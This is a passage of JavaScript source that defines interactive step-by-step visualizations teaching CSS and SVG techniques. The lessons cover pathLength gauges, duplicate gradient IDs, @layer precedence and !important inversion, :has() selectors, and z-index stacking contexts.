                layoutStageSVG(760, 140, label, [
                    { x: 40, y: 46, w: 320, h: 56, label: a, state: aState },
                    { x: 400, y: 46, w: 320, h: 56, label: b, state: bState },
                ]);
            const step = (stage, attr, note) => ({ stage: stackHTML(stage, flagRow("code", [{ t: attr, c: "is-act" }])), note });
            return trace([
                step(frame("Two sizes", "page box: 200 x 200 px", "n-idle", "viewBox: 100 x 100 units", "n-act"), 'width="200" height="200" viewBox="-50 -50 100 100"', "<code>width</code> and <code>height</code> set the box on the page. <code>viewBox</code> sets the drawing units inside it: here <code>100 x 100</code>, so 1 unit is <code>2px</code>."),
                step(frame("Where the origin lands", "unit (-50, -50) = px (0, 0)", "n-idle", "unit (0, 0) = px (100, 100)", "n-done"), '<circle cx="0" cy="0" r="40">', "The window starts at <code>-50 -50</code>, so the point <code>(0, 0)</code> is in the exact middle of the frame."),
                step(frame("The circle on screen", "r = 40 units", "n-idle", "radius on screen = 80px", "n-done"), "screen = (unit - min) x 200 / 100", "A radius of <code>40</code> units is drawn as <code>80px</code>. A bigger <code>width</code> scales the whole drawing with no change to the shapes."),
                step(frame("The length of the ring", "real length: 2 x pi x 40 = 251.33", "n-cmp", 'pathLength="100": count it as 100', "n-act"), '<circle r="40" pathLength="100">', "Dash values normally use the real length, <code>251.33</code> units. <code>pathLength=\"100\"</code> tells the browser to treat the whole ring as <code>100</code>."),
                step(frame("One dash, one full turn", "dash = 100", "n-act", "visible: 100 of 100", "n-done"), "stroke-dasharray: 100", "<code>stroke-dasharray: 100</code> makes one dash as long as the whole ring, followed by an equal gap. With no offset the ring is complete."),
                step(frame("Offset hides the dash", "offset = 100", "n-act", "visible: 0 of 100", "n-idle"), "stroke-dashoffset: 100", "An offset of <code>100</code> shifts the dash completely out of the ring, so only the gap is left."),
                step(frame("A score of 82", "offset = 100 - 82 = 18", "n-act", "visible: 82 of 100", "n-done"), "stroke-dashoffset: calc(100 - var(--score))", "Set <code>--score: 82</code> and the offset becomes <code>18</code>. Exactly <code>82%</code> of the ring shows, and a transition can animate it without JavaScript."),
                step(frame("Where the arc starts", "default start: 3 o'clock", "n-cmp", "rotate(-90deg): 12 o'clock", "n-done"), "transform: rotate(-90deg)", "A circle starts at 3 o'clock. A <code>-90deg</code> turn around <code>(0, 0)</code>, the circle's center, moves the start to the top."),
                step(frame("Theme and reuse", "stroke: currentColor", "n-done", "color comes from CSS", "n-done"), 'stroke="currentColor"', "<code>currentColor</code> takes the CSS <code>color</code> of the element, so hover and dark theme work with one rule."),
                step(frame("Result", "viewBox sets the units", "n-done", "pathLength sets the percent", "n-done"), "--score drives the gauge", "<b>Conclusion.</b> Choose a <code>viewBox</code> that makes the math easy, give the shape <code>pathLength=\"100\"</code>, and drive the dash offset with a custom property."),
            ]);
        },
    };

    VIZ["q22-svg-pathlength"] = {
        title: "Pure-CSS SVG Gauge Sweep & Fixing Duplicate <defs> ID Collisions",
        legend: [["lg-act", "current step"], ["lg-out", "blank icon / mis-sized arc"], ["lg-done", "exact 82% sweep + unique defs"]],
        options: [
            { value: "clean", label: "Optimal: pathLength='100' + Unique / Non-display:none Defs" },
            { value: "bug", label: "Baseline: Guessed Dasharray + Hidden Duplicate id='a'" },
        ],
        build(opt = "clean") {
            const two = (label, a, aState, b, bState) =>
                layoutStageSVG(760, 140, label, [
                    { x: 40, y: 46, w: 320, h: 56, label: a, state: aState },
                    { x: 400, y: 46, w: 320, h: 56, label: b, state: bState },
                ]);
            const step = (stage, chip, c, note) => ({ stage: stackHTML(stage, flagRow("fact", [{ t: chip, c }])), note });
            if (opt === "bug") {
                return trace([
                    step(two("Part 1: the gauge", "circle r = 40", "n-idle", "real length 251.33", "n-cmp"), "stroke-dasharray: 250 (a guess)", "is-act", "The gauge should show a score. The developer guesses that the ring is <code>250</code> units long. It is really <code>2 x pi x 40 = 251.33</code>."),
                    step(two("Aim: 82%", "offset 45", "n-act", "drawn: 250 - 45 = 205", "n-cmp"), "205 / 251.33 = 81.6%", "is-cmp", "The offset <code>45</code> was tuned by hand. It draws <code>205</code> units, which is <code>81.6%</code> and not the wanted <code>82%</code>."),
                    step(two("Score 100", "offset 0", "n-act", "drawn: 250 of 251.33", "n-out"), "gap of 1.33 units", "is-out", "Even a full score cannot close the ring: a small notch of <code>1.33</code> units stays. Change <code>r</code> and every guessed number is wrong."),
                    step(two("Part 2: the icons", 'drawer (display: none): id="a"', "n-idle", 'header icon: id="a"', "n-idle"), "two gradients, one ID", "is-out", "Two exported SVG files both contain <code>&lt;linearGradient id=\"a\"&gt;</code>. The first copy sits inside a hidden mobile drawer."),
                    step(two("The header asks for its paint", "first #a in the document", "n-act", 'header: fill="url(#a)"', "n-act"), "IDs are global in the page", "is-cmp", "SVG IDs share one namespace with the whole HTML page. <code>url(#a)</code> takes the first match, not the gradient in the same SVG."),
                    step(two("Desktop: drawer visible", "gradient can be painted", "n-done", "header icon shows", "n-done"), "bug not visible yet", "is-cmp", "While the drawer is displayed, the borrowed gradient works and looks the same, so tests on a wide screen pass."),
                    step(two("Mobile: drawer hidden", "#a is under display: none", "n-out", "header icon is BLANK", "n-out"), "paint reference fails", "is-out", "When the drawer is <code>display: none</code>, its gradient is not available. The header icon, which was never hidden, disappears."),
                    step(two("Both bugs have one cause", "a guessed length", "n-out", "a shared generic ID", "n-out"), "fix: pathLength + unique IDs", "is-done", "<b>Conclusion.</b> Do not guess lengths: use <code>pathLength=\"100\"</code>. Do not keep generic IDs inside hidden SVG: give every <code>&lt;defs&gt;</code> ID a unique name."),
                ]);
            }
            const gauge = (score) => two("Gauge: --score: " + score, "offset = 100 - " + score + " = " + (100 - score), "n-act", "visible arc: " + score + "%", "n-done");
            return trace([
                step(two("The gauge markup", 'viewBox="-50 -50 100 100"', "n-idle", 'circle r=40 pathLength="100"', "n-act"), "ring counts as 100 units", "is-done", "The circle is centred on <code>(0, 0)</code> and <code>pathLength=\"100\"</code> makes its real length of <code>251.33</code> count as <code>100</code>."),
                step(gauge(0), "stroke-dasharray: 100", "is-act", "With <code>--score: 0</code> the offset is <code>100</code>: the single dash is shifted away and only the grey track shows."),
                step(gauge(40), "calc(100 - var(--score))", "is-act", "At <code>--score: 40</code> the offset is <code>60</code>, so <code>40%</code> of the ring is drawn."),
                step(gauge(82), "exact, no guessing", "is-done", "At <code>--score: 82</code> the offset is <code>18</code>. The <code>transition</code> draws the arc to exactly <code>82%</code>."),
                step(two("Start at the top", "rotate(-90deg)", "n-act", "arc starts at 12 o'clock", "n-done"), "turns around the circle center", "is-done", "A circle begins at 3 o'clock. Rotating <code>-90deg</code> around <code>(0, 0)</code> moves the start to 12 o'clock."),
                step(two("Name for screen readers", 'role="img"', "n-act", 'aria-label="...health score: 82%"', "n-done"), "one image with a name", "is-done", "<code>role=\"img\"</code> and <code>aria-label</code> make a screen reader announce one image with the score."),
                step(two("Shared gradient", '<svg width="0" height="0">', "n-act", "id: tt-brand-grad", "n-done"), "NOT display: none", "is-done", "Shared <code>&lt;defs&gt;</code> live once in a <code>0 x 0</code> absolutely positioned SVG with a unique ID. It takes no space but can still paint."),
                step(two("Hide the drawer", "drawer: display: none", "n-idle", "header icon still painted", "n-done"), "url(#tt-brand-grad) works", "is-done", "Both places use <code>&lt;use href=\"#ico-orb\"&gt;</code>. Hiding one instance has no effect on the gradient that the other one needs."),
                step(two("Result", "exact 82% with no script", "n-done", "icons never go blank", "n-done"), "no getTotalLength()", "is-done", "<b>Conclusion.</b> <code>pathLength=\"100\"</code> turns any stroke into a percentage, and one uniquely named, non-hidden <code>&lt;defs&gt;</code> block keeps gradients working."),
            ]);
        },
    };

    VIZ["t23-cascade-layers"] = {
        title: "@layer Precedence Ladder & The !important Inversion Rule",
        legend: [["lg-act", "current step"], ["lg-done", "winning declaration"], ["lg-out", "overridden"], ["lg-cmp", "!important inverted winner"]],
        options: [
            { value: "normal", label: "Normal Rules: Later Layer Beats Higher Specificity" },
            { value: "important", label: "!important Rules: EARLIER Layer Wins (Inversion!)" },
        ],
        build(opt = "normal") {
            const order = ["reset", "vendor", "components", "utilities", "unlayered"];
            const ladder = (marks, tags = {}) => namedRow("low -> high", order, marks, tags);
            const panes = (a, b) =>
                panesHTML([
                    { title: a[0], items: [{ text: a[1], cls: a[2] }] },
                    { title: b[0], items: [{ text: b[1], cls: b[2] }] },
                ]);
            const step = (a, b, note) => ({ stage: stackHTML(a, b), note });
            if (opt === "important") {
                const inv = (marks, tags = {}) => namedRow("!important: strong -> weak", order, marks, tags);
                return trace([
                    step(ladder({}), panes(["@layer reset", "[hidden] { display: none }", "is-act"], ["@layer utilities", ".flex { display: flex }", "is-act"]), "One element has both the <code>hidden</code> attribute and the class <code>flex</code>. The two rules set <code>display</code> in different layers."),
                    step(ladder({ 0: "is-out", 3: "is-done" }, { 3: "wins" }), panes(["@layer reset", "display: none loses", "is-out"], ["@layer utilities", "display: flex wins", "is-done"]), "With normal declarations the later layer wins. The element that should be hidden is shown, although it has <code>hidden</code>."),
                    step(ladder({ 0: "is-active" }, { 0: "+ !important" }), panes(["@layer reset", "display: none !important", "is-act"], ["@layer utilities", ".flex { display: flex }", "is-out"]), "Add <code>!important</code> to the guard. Every <code>!important</code> declaration beats every normal one, so the element is hidden."),
                    step(ladder({ 0: "is-active", 3: "is-active" }, { 0: "!important", 3: "!important" }), panes(["@layer reset", "display: none !important", "is-act"], ["@layer utilities", "display: flex !important", "is-act"]), "Now a utility also says <code>!important</code>. Two important declarations compete, and the layers must decide again."),
                    step(inv({ 0: "is-done", 3: "is-out" }, { 0: "wins", 3: "loses" }), panes(["@layer reset", "display: none !important", "is-done"], ["@layer utilities", "display: flex !important", "is-out"]), "For <code>!important</code> the layer order is <b>reversed</b>: the earliest layer wins. <code>reset</code> beats <code>utilities</code>, so the element stays hidden."),
                    step(inv({ 0: "is-done", 1: "is-cmp", 2: "is-cmp", 3: "is-cmp", 4: "is-out" }, { 0: "strongest", 4: "weakest" }), flagRow("full ranking", [{ t: "reset > vendor > components > utilities > unlayered", c: "is-cmp" }]), "Unlayered CSS flips too. Among <code>!important</code> rules it is the weakest, although it is the strongest among normal rules."),
                    step(inv({ 0: "is-done" }), flagRow("why", [{ t: "an early layer can protect a rule for good", c: "is-done" }]), "The reason: a base layer can lock a safety rule such as <code>[hidden]</code> that later code cannot break by accident. Browsers reverse user and author styles the same way."),
                    step(inv({ 0: "is-done", 3: "is-out" }), flagRow("takeaway", [{ t: "!important only for guards in early layers", c: "is-done" }]), "<b>Conclusion.</b> Normal rules climb the layer list: later wins. <code>!important</code> rules go the other way: earlier wins. Keep <code>!important</code> out of utilities."),
                ]);
            }
            const vendor = "#dp-root table.dp-grid td.dp-cell.is-today";
            return trace([
                step(ladder({}), flagRow("line 1", [{ t: "@layer reset, vendor, components, utilities;", c: "is-act" }]), "The first line fixes the order of the layers. The position in this list is the priority; unlayered CSS sits above all of them."),
                step(ladder({ 1: "is-active" }, { 1: "(1,3,2)" }), panes(["@layer vendor", vendor + " (1,3,2)", "is-act"], ["@layer utilities", "no rule yet", ""]), "A vendor stylesheet styles today's cell with a long ID selector of specificity <code>(1, 3, 2)</code>."),
                step(ladder({ 1: "is-active", 3: "is-active" }, { 1: "(1,3,2)", 3: "(0,1,0)" }), panes(["@layer vendor", "background: #ff0055", "is-act"], ["@layer utilities", ".bg-brand { background: teal } (0,1,0)", "is-act"]), "Your utility class <code>.bg-brand</code> matches the same cell with only <code>(0, 1, 0)</code>."),
                step(ladder({ 1: "is-out", 3: "is-done" }, { 3: "wins" }), panes(["@layer vendor", "loses: lower layer", "is-out"], ["@layer utilities", "teal wins", "is-done"]), "The cascade compares <b>layers before specificity</b>. <code>utilities</code> is later than <code>vendor</code>, so <code>(0, 1, 0)</code> beats <code>(1, 3, 2)</code>."),
                step(ladder({ 3: "is-active" }), panes(["@layer utilities", ".bg-brand (0,1,0)", "is-out"], ["@layer utilities", ".card .bg-muted (0,2,0) wins", "is-done"]), "Specificity still matters <b>inside</b> one layer: two utilities are compared in the usual way, then by source order."),
                step(ladder({ 3: "is-out", 4: "is-done" }, { 4: "wins" }), panes(["@layer utilities", ".bg-brand", "is-out"], ["no @layer", "td { background: white } (0,0,1)", "is-done"]), "A legacy rule outside every layer beats all of them, even with a weak selector like <code>td</code>. This is the usual surprise."),
                step(ladder({ 0: "is-active", 3: "is-done", 4: "is-dim" }), panes(["@layer reset", "td { background: white }", "is-out"], ["@layer utilities", ".bg-brand wins again", "is-done"]), "Fix: put the legacy rule into <code>@layer reset</code>. It is now the lowest layer and the utility wins again."),
                step(ladder({ 1: "is-active" }), flagRow("third party", [{ t: '@import url("vendor.css") layer(vendor);', c: "is-act" }]), "You do not have to edit third-party files: <code>@import ... layer(vendor)</code> places the whole file into that layer."),
                step(ladder({ 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done" }), flagRow("result", [{ t: "layer decides first, specificity second", c: "is-done" }]), "<b>Conclusion.</b> Declare the layer order on line 1 and keep every stylesheet in a layer. Then priority comes from the architecture, not from longer selectors."),
            ]);
        },
    };

    VIZ["q23-layer-architecture"] = {
        title: "Taming Third-Party Vendor Specificity (1, 3, 2) With @layer",
        legend: [["lg-act", "current step"], ["lg-out", "vendor ID wins / !important debt"], ["lg-done", "(0,1,0) class wins cleanly"]],
        options: [
            { value: "layered", label: "Optimal: @layer reset, vendor, components, utilities" },
            { value: "unlayered", label: "Baseline: Flat Unlayered CSS Clash" },
        ],
        build(opt = "layered") {
            const vendor = "#dp-root table.dp-grid td.dp-cell.is-today";
            const step = (vText, vCls, oText, oCls, cell, cellCls, note, titles = ["vendor rule", "our override"]) => ({
                stage: stackHTML(
                    panesHTML([
                        { title: titles[0], items: [{ text: vText, cls: vCls }] },
                        { title: titles[1], items: [{ text: oText, cls: oCls }] },
                    ]),
                    flagRow("today cell", [{ t: cell, c: cellCls }])
                ),
                note,
            });
            const red = "background: #ff0055";
            const teal = "background: #2dd4bf";
            if (opt === "unlayered") {
                return trace([
                    step(vendor, "is-act", "none yet", "", red, "is-cmp", "The third-party calendar paints today's cell with <code>" + vendor + "</code>. All CSS here is unlayered."),
                    step(vendor, "is-act", ".dp-today-brand", "is-act", red, "is-cmp", "The design system adds one class, <code>.dp-today-brand</code>, with a teal background. The cell matches both rules."),
                    step("(1, 3, 2)", "is-done", "(0, 1, 0)", "is-out", red, "is-out", "Specificity is compared column by column. The vendor has <code>1</code> ID and we have <code>0</code>, so the first column already decides."),
                    step("(1, 3, 2) loaded first", "is-done", "(0, 1, 0) loaded last", "is-out", red, "is-out", "Loading our file last does not help. Source order only counts when specificity is equal."),
                    step("(1, 3, 2)", "is-done", "#dp-root .dp-today-brand (1, 1, 0)", "is-out", red, "is-out", "Copying the vendor ID is not enough either: the IDs now tie at <code>1</code>, but <code>1</code> class is less than <code>3</code>."),
                    step(red, "is-out", teal + " !important", "is-done", teal, "is-done", "The team gives up and adds <code>!important</code>. The cell turns teal."),
                    step("hover, selected, disabled ...", "is-cmp", "each needs !important too", "is-out", "styles fight again", "is-out", "Every later state now has to beat an <code>!important</code> rule, so it also needs <code>!important</code>. The problem spreads."),
                    step("vendor renames #dp-root", "is-out", "our selector no longer matches", "is-out", "update breaks the style", "is-out", "The override is tied to the vendor's internal ID. A library update can break it without any change in your code."),
                    step("specificity decides", "is-out", "who owns the style? unclear", "is-out", "debt", "is-out", "<b>Conclusion.</b> In flat CSS the longest selector wins, not the code that should own the style. Cascade layers remove that fight."),
                ]);
            }
            const t = ["@layer vendor", "@layer components"];
            return trace([
                step("not loaded yet", "", "not written yet", "", "no style", "is-cmp", "The entry stylesheet starts with <code>@layer reset, vendor, components, utilities;</code>. This line fixes the order before any rule exists.", t),
                step('@import url("datepicker.css") layer(vendor);', "is-act", "not written yet", "", red, "is-cmp", "The third-party file is imported into <code>layer(vendor)</code>. Its file does not need any edit.", t),
                step(vendor + " (1, 3, 2)", "is-act", "not written yet", "", red, "is-cmp", "Its strong ID selector still works as before, but only inside the <code>vendor</code> layer.", t),
                step("(1, 3, 2)", "is-act", ".dp-today-brand (0, 1, 0)", "is-act", "two rules match", "is-act", "Our override goes into <code>@layer components</code> as a single class. Both rules set <code>background</code> on the same cell.", t),
                step("layer 2 of 4", "is-out", "layer 3 of 4", "is-done", teal, "is-done", "The cascade checks the layer first. <code>components</code> comes after <code>vendor</code>, so it wins and specificity is never compared.", t),
                step("file order changed", "is-cmp", "still in the later layer", "is-done", teal, "is-done", "The order of the rules in the files no longer matters. The list on line 1 decides.", t),
                step("vendor adds :hover rules", "is-cmp", "one class is still enough", "is-done", teal, "is-done", "A library update with even stronger selectors stays inside <code>vendor</code> and cannot take over your class.", t),
                step("no ID copied", "is-done", "no !important", "is-done", teal, "is-done", "Check the result in DevTools: the computed background is <code>#2dd4bf</code>, and the vendor declaration is crossed out.", t),
                step("third-party code: low layer", "is-done", "your code: higher layer", "is-done", "teal, no hacks", "is-done", "<b>Conclusion.</b> Put third-party CSS into an early layer and your own CSS into a later one. A <code>(0, 1, 0)</code> class then beats <code>(1, 3, 2)</code>.", t),
            ]);
        },
    };

    VIZ["t24-has-relational"] = {
        title: "Relational :has() Queries & Pre-Filtered :nth-child(even of :not([hidden]))",
        legend: [["lg-done", "matched & adapted"], ["lg-out", "hidden / not matched"], ["lg-act", "querying"]],
        build() {
            const step = (selector, stage, note) => ({ stage: stackHTML(flagRow("selector", [{ t: selector, c: "is-act" }]), stage), note });
            const card = (kids, state, sub) =>
                layoutStageSVG(760, 126, ".card", [
                    { x: 40, y: 44, w: 320, h: 56, label: kids, state: "n-act" },
                    { x: 400, y: 44, w: 320, h: 56, label: sub, state },
                ]);
            const rows = (marks, tags) => namedRow("rows", ["r1", "r2", "r3", "r4", "r5"], marks, tags);
            return trace([
                step(".card .title", card("classic CSS looks down", "n-idle", "parent cannot react"), "Classic selectors point downward or to later siblings. A parent could not change because of what is inside it."),
                step(".card:has(> figure)", card("children: h2, p", "n-idle", "no figure: 1 column"), "<code>:has()</code> looks inside the card. There is no direct <code>&lt;figure&gt;</code> child, so the rule does not match."),
                step(".card:has(> figure)", card("children: figure, div", "n-done", "matches: 2 columns"), "A card with a <code>&lt;figure&gt;</code> child matches and switches to a two-column grid. No modifier class is needed."),
                step("h2:has(+ .eyebrow-sub)", namedRow("siblings", ["h2", "p.eyebrow-sub"], { 0: "is-done", 1: "is-active" }, { 0: "selected", 1: "found after it" }), "With <code>+</code> the query looks at the next sibling. The <code>h2</code> before a subtitle gets a smaller bottom margin."),
                step(".form-row:has(input:user-invalid)", namedRow("row", [".form-row", "label", "input"], { 0: "is-done", 1: "is-done", 2: "is-out" }, { 2: ":user-invalid" }), "A state of a child can style the parent: the label of an invalid input turns red, with no JavaScript."),
                step("tr:nth-child(even)", rows({ 1: "is-out", 3: "is-done" }, { 1: "hidden", 3: "striped" }), "Zebra stripes by DOM position: rows 2 and 4 are even. Row 2 is <code>hidden</code>, so visible <code>r1</code> and <code>r3</code> sit together with the same colour."),
                step("tr:nth-child(even of :not([hidden]))", rows({ 1: "is-out" }, { 0: "#1", 2: "#2", 3: "#3", 4: "#4" }), "The <code>of</code> part filters first. The hidden row is skipped and the visible rows are numbered 1 to 4."),
                step("tr:nth-child(even of :not([hidden]))", rows({ 1: "is-out", 2: "is-done", 4: "is-done" }, { 2: "#2 striped", 4: "#4 striped" }), "<code>even</code> now means visible numbers 2 and 4, which are <code>r3</code> and <code>r5</code>. The stripes alternate again."),
                step(".card:has(> figure)  ->  (0, 1, 1)", namedRow("specificity", [".card (0,1,0)", "figure (0,0,1)"], { 0: "is-cmp", 1: "is-cmp" }), "<code>:has()</code> adds the specificity of its strongest argument: <code>(0, 1, 0)</code> for the class plus <code>(0, 0, 1)</code> for <code>figure</code>."),
                step("parent, sibling, state, filtered count", namedRow("used", [":has(>)", ":has(+)", ":has(:user-invalid)", "nth-child(of)"], { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done" }), "<b>Conclusion.</b> <code>:has()</code> lets an element react to its children, siblings and states, and <code>:nth-child(... of S)</code> counts only the elements you care about."),
            ]);
        },
    };

    VIZ["q24-has-adaptive-card"] = {
        title: "Self-Adapting Card & Form Field: Prop-Drilling vs :has() Queries",
        legend: [["lg-act", "current step"], ["lg-out", "wrong layout / extra work"], ["lg-done", "zero-class :has() adaptation"]],
        options: [
            { value: "has", label: "Optimal: :has(> figure) + :has(+ .sub) + :has(:user-invalid)" },
            { value: "props", label: "Baseline: Manual Modifier Classes & JS Listeners" },
        ],
        build(opt = "has") {
            const card = (label, a, aState, b, bState) =>
                layoutStageSVG(760, 126, label, [
                    { x: 40, y: 44, w: 200, h: 56, label: a, state: aState },
                    { x: 256, y: 44, w: 464, h: 56, label: b, state: bState },
                ]);
            const one = (label, text, state) => layoutStageSVG(760, 126, label, [{ x: 40, y: 44, w: 680, h: 56, label: text, state }]);
            const step = (stage, chip, c, note) => ({ stage: stackHTML(stage, flagRow("css / code", [{ t: chip, c }])), note });
            if (opt === "props") {
                return trace([
                    step(card("Card with image", "figure", "n-idle", "title and text", "n-idle"), ".feature-card--has-figure", "is-act", "The layout depends on a modifier class. Whoever renders the card must add <code>.feature-card--has-figure</code> when there is an image."),
                    step(one("A flag travels down", "page -> list -> wrapper -> card: hasFigure", "n-cmp"), "4 layers pass one boolean", "is-cmp", "The flag has to be passed through every component layer. A second flag, <code>.h2--has-sub</code>, does the same for the subtitle."),
                    step(card("Markup and class agree", "figure", "n-done", "title and text", "n-done"), "class present, figure present", "is-done", "While the data is complete, the two copies of the truth agree and the card looks right."),
                    step(card("The CMS returns no image", "text block", "n-out", "empty column", "n-out"), "class present, figure missing", "is-out", "The image is empty but the flag is still true. The text is squeezed into the <code>200px</code> column and the wide column stays empty."),
                    step(one("The opposite mistake", "figure without the class: stacked, not side by side", "n-out"), "class forgotten", "is-out", "Another caller sends a figure but forgets the class. The image and the text stack instead of forming two columns."),
                    step(one("Form field errors", "input invalid, label still grey", "n-idle"), "CSS cannot reach the label from the input", "is-cmp", "Without <code>:has()</code>, an invalid input cannot style its own row or the label before it."),
                    step(one("So JavaScript mirrors the state", "blur, input, invalid listeners toggle a class", "n-act"), "row.classList.toggle(\"is-error\", ...)", "is-act", "Script listens to several events only to copy the input state onto the parent. A missed event leaves a red label on a valid field."),
                    step(one("Two sources of truth", "DOM content and class names can differ", "n-out"), "keep them in sync by hand", "is-out", "<b>Conclusion.</b> Modifier classes repeat what the DOM already says, and they go wrong when the copies differ. Let CSS read the DOM with <code>:has()</code>."),
                ]);
            }
            return trace([
                step(one("Plain card", "title and text in one column", "n-idle"), ".feature-card { display: grid }", "is-act", "The card starts as a simple one-column grid. The HTML has no modifier class at all."),
                step(card("The card has a figure", "figure", "n-act", "title and text", "n-done"), ".feature-card:has(> figure)", "is-done", "The rule matches because a direct <code>&lt;figure&gt;</code> child exists. The columns become <code>200px minmax(0, 1fr)</code>."),
                step(one("The CMS returns no image", "one full-width column", "n-done"), ":has(> figure) no longer matches", "is-done", "Without the <code>&lt;figure&gt;</code> the rule stops matching by itself. No empty column is possible."),
                step(one("Heading alone", "h2 margin below: 1rem", "n-idle"), ".feature-card h2 { margin-block: 0 1rem }", "is-act", "A heading with no subtitle keeps the normal space below it."),
                step(one("Heading with subtitle", "h2 margin below: 0.25rem", "n-done"), "h2:has(+ .eyebrow-sub)", "is-done", "When <code>.eyebrow-sub</code> follows directly, the heading selects itself and moves closer to it."),
                step(one("Form row, untouched", "label: normal colour", "n-idle"), "pattern + required", "is-act", "The cluster field is empty on load. <code>:user-invalid</code> does not match yet, so nothing is red."),
                step(one("User types a capital and leaves", "label: red", "n-out"), ".form-row:has(input:user-invalid) label", "is-act", "The value breaks the pattern. The input matches <code>:user-invalid</code>, so the row matches too and its label turns red."),
                step(one("User fixes the value", "label: normal again", "n-done"), "rule stops matching", "is-done", "After a valid value the selector no longer matches. No listener had to remove a class."),
                step(one("Result", "0 modifier classes, 0 state listeners", "n-done"), ":has(>)  :has(+)  :has(:user-invalid)", "is-done", "<b>Conclusion.</b> The DOM is the only source of truth: <code>:has()</code> reads children, siblings and input state, so the styles cannot get out of sync."),
            ]);
        },
    };

    VIZ["t25-stacking-contexts"] = {
        title: "Why z-index: 99999 Loses to z-index: 1 Across Sibling Stacking Contexts",
        legend: [["lg-out", "trapped / covered"], ["lg-done", "paints on top"], ["lg-act", "being compared"]],
        build() {
            const W = 800, H = 220;
            const nodes = {
                root: { x: 290, y: 12, w: 220, h: 38, label: "root <html> context" },
                cardA: { x: 60, y: 86, w: 290, h: 44, label: ".card-a" },
                tip: { x: 85, y: 164, w: 240, h: 40, label: ".tooltip z: 99999" },
                cardB: { x: 450, y: 86, w: 290, h: 44, label: ".card-b z: 1" },
            };
            const edges = [{ a: "root", b: "cardA" }, { a: "cardA", b: "tip" }, { a: "root", b: "cardB" }];
            const g = (n, sub, e = {}, label = {}) => scene(W, H, nodes, edges, { n, sub, e, label });
            return trace([
                { stage: g({}, { tip: "a child of .card-a" }), note: "Two sibling cards. <code>.card-a</code> contains a tooltip with <code>z-index: 99999</code>, and <code>.card-b</code> has <code>position: relative; z-index: 1</code>." },
                { stage: g({ cardA: "n-act" }, { cardA: "transform: translateY(0)" }, { "root>cardA": "e-act" }), note: "<code>.card-a</code> still has <code>transform: translateY(0)</code> from an animation. It moves nothing, but it creates a new <b>stacking context</b>." },
                { stage: g({ cardA: "n-cmp", tip: "n-act" }, { tip: "99999 counts only inside .card-a" }, { "cardA>tip": "e-act" }), note: "The tooltip's <code>99999</code> orders it only against other things inside <code>.card-a</code>. There it is on top." },
                { stage: g({ cardA: "n-act", tip: "n-cmp", cardB: "n-act" }, { cardA: "level 0 in root", cardB: "level 1 in root" }, { "root>cardA": "e-act", "root>cardB": "e-act" }), note: "In the root context only the two cards are compared. <code>.card-a</code> takes part as one flat layer at level <code>0</code>, <code>.card-b</code> at level <code>1</code>." },
                { stage: g({ cardA: "n-out", tip: "n-out", cardB: "n-done" }, { cardB: "paints over the tooltip" }, { "root>cardB": "e-done" }), note: "<code>1 &gt; 0</code>, so <code>.card-b</code> is painted above the whole of <code>.card-a</code>, tooltip included." },
                { stage: g({ cardA: "n-out", tip: "n-out", cardB: "n-done" }, { tip: "still covered" }, {}, { tip: ".tooltip z: 999999999" }), note: "Raising the tooltip to <code>999999999</code> changes nothing. The number never leaves <code>.card-a</code>." },
                { stage: g({ cardA: "n-idle", tip: "n-act", cardB: "n-cmp" }, { cardA: "transform removed: no context", tip: "now compared in root" }, { "cardA>tip": "e-act" }), note: "Fix 1: remove the leftover <code>transform</code> (here: the <code>forwards</code> fill of the animation). <code>.card-a</code> is no longer a stacking context." },
                { stage: g({ tip: "n-done", cardB: "n-cmp" }, { tip: "99999 > 1: on top" }), note: "Now the tooltip competes directly in the root context, and <code>99999</code> beats <code>1</code>." },
                { stage: g({ cardA: "n-cmp", tip: "n-done", cardB: "n-cmp" }, { tip: "popover: in the top layer" }, {}, { tip: ".tooltip[popover]" }), note: "Fix 2: if the transform must stay, make the tooltip a <code>popover</code>. The top layer is painted above every stacking context." },
                { stage: g({ root: "n-done", tip: "n-done" }, { tip: "compare contexts first" }), note: "<b>Conclusion.</b> <code>z-index</code> works only inside its stacking context. When a huge value loses, look for the ancestor that created the context, such as <code>transform</code> or <code>opacity</code>." },
            ]);
        },
    };

    VIZ["q25-isolation-stacking"] = {
        title: "Containing z-index: -1 Flourishes With isolation: isolate",
        legend: [["lg-act", "current step"], ["lg-out", "sinks behind dark panel!"], ["lg-done", "between panel & text"]],
        options: [
            { value: "isolated", label: "Optimal: .highlight { isolation: isolate }" },
            { value: "sunk", label: "Baseline: Unisolated ::before { z-index: -1 }" },
        ],
        build(opt = "isolated") {
            const paint = (names, marks = {}, tags = {}) => namedRow("painted 1st -> last", names, marks, tags);
            const step = (stage, seen, c, note) => ({ stage: stackHTML(stage, flagRow("user sees", [{ t: seen, c }])), note });
            if (opt === "sunk") {
                const full = ["root background", "::before (z: -1)", ".feature-panel bg", "h2 text"];
                return trace([
                    step(paint([".feature-panel", "h2", "h2::before"], { 0: "is-active" }), "goal: teal bar behind the heading", "is-act", "The markup is a dark panel with a heading. A teal <code>::before</code> bar should sit behind the heading text."),
                    step(paint(["::before", "h2 text"], { 0: "is-active" }, { 0: "z-index: -1" }), "bar should go behind the text", "is-act", "To get the bar behind the letters, the developer gives it <code>z-index: -1</code>."),
                    step(paint(["html: context", "panel: none", "h2: none"], { 0: "is-done", 1: "is-out", 2: "is-out" }), "only the root is a stacking context", "is-cmp", "<code>h2</code> has <code>position: relative</code> but no <code>z-index</code>, so it creates no context. The panel creates none either. The <code>-1</code> belongs to the root."),
                    step(paint(["root background"], { 0: "is-done" }), "page background", "is-cmp", "The root context paints back to front. First comes its own background."),
                    step(paint(["root background", "::before (z: -1)"], { 1: "is-active" }), "bar is visible for this moment", "is-act", "Second come children with a negative <code>z-index</code>. The bar is painted now, very early."),
                    step(paint(full.slice(0, 3), { 1: "is-out", 2: "is-active" }, { 1: "covered", 2: "covers it" }), "dark panel, no bar", "is-out", "Then the normal blocks are painted. The panel's <code>#11151a</code> background covers the bar completely."),
                    step(paint(full, { 1: "is-out" }, { 1: "hidden" }), "heading with no highlight", "is-out", "The heading text is painted on the panel. The bar exists in DevTools but cannot be seen."),
                    step(paint(full, { 1: "is-out" }), "magic numbers do not solve it", "is-out", "Adding <code>z-index: 1</code> and <code>2</code> to panels and text only creates more levels to manage."),
                    step(paint(["panel bg", "::before", "h2 text"], { 1: "is-done" }), "needed: a floor on the h2", "is-done", "<b>Conclusion.</b> A negative <code>z-index</code> child sinks to the floor of the nearest stacking context. Make the heading that context with <code>isolation: isolate</code>."),
                ]);
            }
            const order = [".feature-panel bg", "::before (z: -1)", "h2 text"];
